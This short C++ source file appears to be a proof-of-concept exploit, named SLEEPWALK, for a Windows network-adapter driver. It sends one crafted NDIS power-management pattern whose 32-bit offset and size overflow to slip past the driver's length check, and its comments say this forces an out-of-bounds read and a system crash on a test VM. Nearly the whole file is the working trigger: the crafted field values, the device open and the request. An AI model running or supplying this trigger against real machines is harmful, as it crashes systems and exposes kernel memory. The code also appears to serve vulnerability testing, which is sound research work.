// SLEEPWALK: 32-bit PatternOffset + PatternSize wraps past the extent check.
// One request is expected to bugcheck the authorized test VM (0xD1 read).
#include "../common/intelpro.hpp"

#include <cwchar>

int wmain(int argc, wchar_t** argv) {
    if (argc != 3 || std::wcscmp(argv[1], L"--trigger") != 0) {
        std::puts("usage: sleepwalk.exe --trigger <device-path>  (crash-capable)");
        return 2;
    }
    if (!intelpro::require_medium()) return 3;
    HANDLE device = intelpro::open_device(argv[2]);
    if (device == INVALID_HANDLE_VALUE) return 4;

    // NDIS_PM_PACKET_PATTERN is 24 bytes. The 32-bit sum below becomes 0x18,
    // so the driver's check accepts a 24-byte payload and later reads 2 GiB out.
    std::vector<BYTE> pattern(24);
    intelpro::write<DWORD>(pattern, 8, 0);            // MaskSize
    intelpro::write<DWORD>(pattern, 12, 0x80000000);  // PatternOffset
    intelpro::write<DWORD>(pattern, 16, 0x80000018);  // PatternSize
    std::printf("TRIGGER|oid=0xfd010103|payload=24|wrapped_extent=0x%08lx\n",
                intelpro::read<DWORD>(pattern, 12) +
                intelpro::read<DWORD>(pattern, 16));
    std::fflush(stdout);
    const auto r = intelpro::set(device, 0xfd010103, pattern);
    intelpro::print_result("RETURN", r);
    CloseHandle(device);
    return r.ok ? 0 : 5;
}
